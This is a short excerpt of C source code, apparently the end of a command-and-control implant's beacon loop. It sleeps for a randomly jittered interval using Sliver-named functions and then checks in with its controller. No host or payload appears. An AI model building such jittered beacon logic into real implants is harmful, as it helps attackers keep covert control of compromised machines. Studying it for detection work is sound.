      sleep_ms += beacon_rand_u64() % (uint64_t)(cur_jitter_ns / 1000000LL + 1);
    }
    if (sleep_ms == 0) {
      sleep_ms = 1000;
    }
    sliver_sleep_ms((uint32_t)sleep_ms);
    (void)beacon_checkin(&cfg, id, &next_checkin);
  }
}
